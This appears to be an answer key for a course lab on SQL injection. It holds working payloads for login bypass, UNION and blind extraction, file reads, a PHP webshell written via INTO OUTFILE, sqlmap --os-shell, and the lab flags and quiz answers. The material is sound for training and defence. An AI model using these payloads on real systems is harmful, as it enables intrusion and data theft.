# Answers: SQL Injection Attacks — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 07 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Exact version strings and byte sizes
depend on the day you built the images, so match the **shape** of the output, not the exact numbers.
CLI commands run inside the attacker after `docker exec -it pen200-m07-kali bash`; from Kali the target
is `http://pen200-m07-web/`, and from your host it is `http://127.0.0.1:8080/`. The flags are fixed lab
constants and are revealed here — try each exercise before reading on.

**Flag / value summary (for self-checking):**

| Ex. | Skill | Value |
|-----|-------|-------|
| 2 | Auth bypass (MySQL) | `FLAG-AUTHBYPASS-9f2c4a7e` |
| 3 | UNION extraction (MySQL) | `FLAG-UNION-3b8d16f0` |
| 5 | Blind SQLi: admin hash | `2d65c509dae7eac873ad1449afb5b1c6` (MD5 of `Autumn2024!`) |
| 6 | File read (MySQL) | `FLAG-FILEREAD-c41a7e92` |
| 7 | UNION extraction (PostgreSQL) | `FLAG-PGSQL-7e21c6b8` |
| 8 | RCE (MySQL `INTO OUTFILE`) | `FLAG-RCE-5d93b0a4` |

> **URL-encoding note.** Many payloads contain spaces, quotes, `%`, `#` and `+`. With `curl`, either
> let the shell pass the literal string inside single quotes (as shown) or use
> `--data-urlencode`/`-G`. In a browser or Burp you must URL-encode them. `-- ` (comment) needs its
> trailing space; `-- -` makes it visible and safe.

---

## Exercise 1 — Find and confirm the injection points

**product.php (numeric, MySQL).** A bare quote throws a visible error; arithmetic proves it is numeric:

```bash
curl -s "http://pen200-m07-web/product.php?id=1'" | grep -i error
# Database error: You have an error in your SQL syntax; ... near ''' at line 1

curl -s 'http://pen200-m07-web/product.php?id=1 AND 1=1' | grep -o 'Widget A'   # Widget A  (true)
curl -s 'http://pen200-m07-web/product.php?id=1 AND 1=2' | grep -c 'Widget A'   # 0         (false)
```

→ **Injectable, numeric context, renders both data and errors** (so UNION *and* error-based work).

**search.php (string in LIKE, MySQL).** No data is ever echoed and no error appears — only the
found/not-found line:

```bash
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND '1'='1" | grep -o 'Products found.'      # true
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND '1'='2" | grep -o 'No products found.'   # false
```

→ **Injectable, string-in-`LIKE` context, BLIND boolean oracle only.**

**login.php (string, MySQL).** Submitting a quote in `username` changes the query (see Exercise 2).
→ **Injectable, single-quoted string context.**

**report.php (string, PostgreSQL).** The error text is unmistakably PostgreSQL, not MySQL:

```bash
curl -s "http://pen200-m07-web/report.php?region=x'" | grep -i error
# Database error: SQLSTATE[42601]: ... unterminated quoted string ... (PostgreSQL)
```

→ **Injectable, single-quoted string context, different DBMS.**

**Record:** four injectable inputs; product renders data+errors, search is blind, login/report are
string-quoted; report is PostgreSQL.

---

## Exercise 2 — Authentication bypass (Flag A)

The login query is `... WHERE username='$u' AND password_hash='$ph'`. Comment out the password check
from inside `username`:

```
username:  admin'-- -
password:  anything
```

```bash
curl -s -X POST http://pen200-m07-web/login.php \
  --data-urlencode "username=admin'-- -" --data-urlencode 'password=x' | grep -i 'token\|role'
# role: admin
# Dashboard token: FLAG-AUTHBYPASS-9f2c4a7e
```

The resulting query is `... WHERE username='admin'-- -' AND password_hash='...'`; everything after
`-- ` is a comment, so only `username='admin'` matters. If you did not know a username,
`' OR 1=1-- -` returns the first row (often admin). **Flag A: `FLAG-AUTHBYPASS-9f2c4a7e`.**

*Why filtering fails / correct fix:* blocklists are bypassable (`OoRr`, comments, encodings); the fix
is a prepared statement so `admin'-- -` can only ever be a literal username value.

---

## Exercise 3 — Column count and UNION extraction (Flag B)

Column count via `ORDER BY`:

```bash
curl -s 'http://pen200-m07-web/product.php?id=1 ORDER BY 4' | grep -ci error   # 0  (ok)
curl -s 'http://pen200-m07-web/product.php?id=1 ORDER BY 5' | grep -i error     # Unknown column '5' -> 4 columns
```

Map displayed positions with a no-match base row:

```bash
curl -s 'http://pen200-m07-web/product.php?id=0 UNION SELECT 1,2,3,4'
# table row: 2 | 3 | 4   -> positions 2,3,4 are rendered
```

Environment, then the secret:

```bash
curl -s 'http://pen200-m07-web/product.php?id=0 UNION SELECT 1,version(),database(),current_user()'
# 8.0.40 | acmestore | webuser@%

curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,CONCAT_WS(0x3a,name,value),3,4 FROM secrets"
# union_flag:FLAG-UNION-3b8d16f0
```

**Flag B: `FLAG-UNION-3b8d16f0`.** Column count 4; positions 2/3/4 display; DB `acmestore`, user
`webuser`.

---

## Exercise 4 — Enumerate the schema

List tables, then columns of `users`, then dump it:

```bash
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(table_name SEPARATOR 0x0a),3,4 \
  FROM information_schema.tables WHERE table_schema=database()"
# dashboard / products / secrets / users

curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(column_name SEPARATOR 0x0a),3,4 \
  FROM information_schema.columns WHERE table_name=0x7573657273"   # 'users'
# id / username / password_hash / role

curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(username,0x3a,role,0x3a,password_hash SEPARATOR 0x0a),3,4 FROM users"
# admin:admin:2d65c509dae7eac873ad1449afb5b1c6
# jsmith:customer:4ca7c5c27c2314eecc71f67501abb724
# agarcia:customer:5f4dcc3b5aa765d61d8327deb882cf99
```

**admin** is the privileged user; its hash is `2d65c509dae7eac873ad1449afb5b1c6`.

*Dead end worth knowing:* omitting `WHERE table_schema=database()` dumps hundreds of
`information_schema`/`mysql`/`sys` rows and buries the four app tables — always scope to
`database()`.

---

## Exercise 5 — Blind SQLi: exfiltrate the admin hash (Flag C)

The oracle is boolean only. Confirm it responds to data comparisons:

```bash
# is the 1st hash char's ASCII > '7' (0x37)?  -> "Products found." means yes
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND \
  ASCII(SUBSTRING((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1))>0x37-- -" \
  | grep -o 'Products found.'
```

Automate the 32 characters with the included script:

```bash
python3 answers/blind_exfil.py                      # from Kali
# or from your host:
python3 answers/blind_exfil.py http://127.0.0.1:8080/
# [*] value length: 32
# 2d65c509dae7eac873ad1449afb5b1c6
# [+] recovered: 2d65c509dae7eac873ad1449afb5b1c6
```

The script closes the `LIKE` wildcard (`widget%' AND ... -- -`) and binary-searches each character's
ASCII code. **Admin hash: `2d65c509dae7eac873ad1449afb5b1c6`.**

Time-based oracle on the same point (proves it even without the boolean text):

```bash
time curl -s "http://pen200-m07-web/search.php?q=widget%25' AND IF(1=1,SLEEP(5),0)-- -" >/dev/null   # ~5s
time curl -s "http://pen200-m07-web/search.php?q=widget%25' AND IF(1=2,SLEEP(5),0)-- -" >/dev/null   # ~0s
```

Bonus — crack it (MD5 is mode 0):

```bash
echo '2d65c509dae7eac873ad1449afb5b1c6' > hash.txt
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt      # -> Autumn2024! if present in the list
```

(`Autumn2024!` may not be in stock `rockyou`; the measurable deliverable is the hash itself. A custom
rule/mask or a wordlist containing it will recover the plaintext — the point is that blind SQLi plus a
weak unsalted hash ends in a usable credential.)

---

## Exercise 6 — Read a file from the DB server (Flag D)

Confirm the privilege and the file setting, then read:

```bash
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(privilege_type),3,4 \
  FROM information_schema.user_privileges"
# ... ,FILE, ...        <- the FILE privilege is present

curl -s 'http://pen200-m07-web/product.php?id=0 UNION SELECT 1,@@secure_file_priv,3,4'
# (empty)               <- no restriction: read/write anywhere mysqld can

curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,LOAD_FILE('/opt/db_flag.txt'),3,4"
# FLAG-FILEREAD-c41a7e92 ...
```

**Flag D: `FLAG-FILEREAD-c41a7e92`.** On a real target the same primitive reads `/etc/passwd`, app
config files holding DB creds, SSH private keys, etc.

*Dead end:* a `NULL` here would mean missing `FILE` privilege, a restrictive `secure_file_priv`, a
non-world-readable file, or a bad path — not a dead injection.

---

## Exercise 7 — PostgreSQL UNION (Flag F)

The report page is PostgreSQL (two columns). Fingerprint, count, extract:

```bash
curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT version(),current_user::text--+"
# PostgreSQL 16.4 ... | reportuser

curl -s "http://pen200-m07-web/report.php?region=none' ORDER BY 2--+"    # ok
curl -s "http://pen200-m07-web/report.php?region=none' ORDER BY 3--+"    # error -> 2 columns

curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT table_name::text,'x' FROM information_schema.tables--+" | grep -i report
# ... report_secrets ...

curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT label,token FROM report_secrets--+"
# pg_flag | FLAG-PGSQL-7e21c6b8
```

**Flag F: `FLAG-PGSQL-7e21c6b8`.** Differences applied vs MySQL: string break-out `'` and `--+`
comment; `version()` not `@@version`; PostgreSQL's **strict UNION type matching** forced the `::text`
casts on `current_user`/`table_name` (both are the `name` type) to match the original `varchar`
columns; no `CONCAT_WS`/`GROUP_CONCAT` (use `||` and `string_agg`); and `reportuser` is a plain owner
(not superuser), so `pg_read_file()` / `COPY ... TO` are **not** available here — PostgreSQL file access
needs superuser.

---

## Exercise 8 — RCE via SQLi + sqlmap (capstone)

### Part 1 — manual RCE with `INTO OUTFILE`

The webshell `<?php echo '<pre>'; system($_GET['c']); ?>` as hex is
`3c3f706870206563686f20273c7072653e273b2073797374656d28245f4745545b2763275d293b203f3e`. Write it into
the shared `uploads/` directory (same volume Apache serves), then call it:

```bash
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,\
0x3c3f706870206563686f20273c7072653e273b2073797374656d28245f4745545b2763275d293b203f3e,3,4 \
INTO OUTFILE '/var/www/html/uploads/s.php'"

curl -s 'http://pen200-m07-web/uploads/s.php?c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -s 'http://pen200-m07-web/uploads/s.php?c=cat%20/flag.txt'
# FLAG-RCE-5d93b0a4 ...
```

**Flag E: `FLAG-RCE-5d93b0a4`.** This worked because `webuser` holds `FILE`, `secure_file_priv` is
empty, and `uploads/` is a volume shared by the db and web containers so MySQL's write lands where
Apache serves it. From here you would upgrade to a reverse shell (later modules).

*Dead end:* if `uploads/` were not writable by the mysqld user, `INTO OUTFILE` fails with
`Can't create/write to file`. The lab's entrypoint chmods it `0777` so the cross-container write
succeeds.

### Part 2 — sqlmap

```bash
# fingerprint + confirm
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch --banner
# ... back-end DBMS: MySQL >= 8 ; parameter 'id' is injectable (boolean/error/UNION/time)

# dump the users table
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch -D acmestore -T users --dump
# recovers id / username / password_hash / role for all three users (same as Exercise 4)

# the login POST: capture it in Burp, save as login.req, then:
sqlmap -r login.req --batch -p username --dbms=mysql
```

`sqlmap` reports the same injection on `id` you found by hand (and typically picks UNION/error for
speed). Compare: your manual UNION proved 4 columns and read `secrets`; sqlmap classifies the point and
dumps automatically — but for the OSCP report you must still state the technique and a reproducing
payload, which is exactly the manual vector above.

Optional: `sqlmap ... --file-read=/opt/db_flag.txt` and `--os-shell` reproduce Exercises 6 and 8 Part 1
automatically (the latter uses the same `FILE`/OUTFILE primitive).

**Final record:** all six values, each tied to its request, plus the top fixes — parameterised queries
everywhere, revoke `FILE` from `webuser`, set `secure_file_priv` to a safe directory, and stop
returning raw DB errors to clients.

---

## Self-check quiz

1. You confirm injection with `?id=1 AND 1=1` (works) and `?id=1 AND 1=2` (no rows), but a single quote
   causes no error and UNION never renders. Which extraction technique fits, and why?
2. On `product.php`, `ORDER BY 4` succeeds and `ORDER BY 5` errors. How many columns must your
   `UNION SELECT` have, and why do you use `id=0` (or a negative id) in the UNION request?
3. Write the MySQL UNION payload that lists the tables of the *current* database only, and explain the
   `WHERE table_schema=database()` clause.
4. Why does the login payload `admin'-- -` bypass authentication, and why is "escape or ban quotes" an
   inadequate fix?
5. In the blind exercise, what exactly is the "oracle", and why must you *binary-search* each character
   instead of testing equality for every possible value?
6. Give the three conditions that all had to be true for the `INTO OUTFILE` webshell to result in code
   execution in this lab.
7. Name two concrete syntax differences you used against the PostgreSQL page versus the MySQL pages.
8. `LOAD_FILE('/etc/shadow')` returns `NULL` though you have the `FILE` privilege. Give two plausible
   reasons.
9. What is the single most effective fix for every injection point in this lab, and how does it stop the
   attack at a structural level?
10. Why should you still exploit a parameter by hand even when `sqlmap` already dumped the database?

### Answers

1. **Boolean-based blind** (in-band is out because no data and no error are returned; the page still
   changes between true and false, so you read one bit per request). A time-based test with `SLEEP()`
   is the fallback if even that differential disappears.
2. **Four** columns (count = highest working `ORDER BY`). `id=0` returns no base rows, so only your
   injected UNION row is rendered, making the output unambiguous.
3. `?id=0 UNION SELECT 1,GROUP_CONCAT(table_name SEPARATOR 0x0a),3,4 FROM information_schema.tables
   WHERE table_schema=database()`. Without `table_schema=database()` you also dump every system schema's
   tables, hiding the application's own.
4. The `-- ` comments out the `AND password_hash='...'` test, so the query evaluates only
   `username='admin'` and returns the admin row regardless of password. Filtering fails because
   blocklists are bypassable (comments, case, encoding); a **prepared statement** makes the input a pure
   value that can never alter query structure.
5. The oracle is the **"Products found." / "No products found." message** — a single true/false bit per
   request. Binary search over the ASCII range needs ~7 requests per character (log2 of ~95) instead of
   up to ~95 equality tests, so it is far faster.
6. (a) the DB user held the **`FILE`** privilege; (b) **`secure_file_priv`** was empty (writes allowed
   anywhere); (c) the write path (`uploads/`) was a **web-served directory writable by the mysqld
   process** — here a volume shared between the db and web containers.
7. Any two of: `||` concatenation instead of `CONCAT`/`CONCAT_WS`; `version()` instead of `@@version`;
   `string_agg()` instead of `GROUP_CONCAT()`; `pg_sleep()` instead of `SLEEP()`; `--+` comment style.
8. The file is not readable by the OS user running mysqld (e.g. `/etc/shadow` is root-only), or
   `secure_file_priv` is set to a directory that excludes the path (or the path is simply wrong).
9. **Parameterised queries / prepared statements.** They send the SQL text and the data on separate
   channels, so attacker input is bound as a value and can never be parsed as SQL syntax — which is the
   root cause of every technique in the lab. (Pair it with least privilege to contain any residual bug.)
10. You must be able to **reproduce and explain** the vector (technique + a working payload) in the
    report, sqlmap can be noisy/blocked, and understanding the manual path lets you adapt when
    automation stalls (odd quoting, filters, column types).
